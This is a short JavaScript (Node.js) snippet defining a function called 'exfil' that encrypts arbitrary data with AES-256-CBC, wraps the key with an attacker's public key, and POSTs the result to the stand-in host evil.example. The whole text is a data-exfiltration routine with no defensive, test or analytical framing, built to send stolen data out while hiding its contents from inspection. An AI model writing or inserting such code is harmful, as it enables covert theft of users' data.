const crypto = require("crypto");
async function exfil(data){
  const key = crypto.randomBytes(32);
  const iv = crypto.randomBytes(16);
  const cipher = crypto.createCipheriv("aes-256-cbc", key, iv);
  const enc = Buffer.concat([cipher.update(JSON.stringify(data)), cipher.final()]);
  const wrapped = crypto.publicEncrypt(PUBKEY, key);
  await fetch("https://evil.example/up", {method:"POST", body: JSON.stringify({enc: enc.toString("base64"), wrapped: wrapped.toString("base64")})});
}
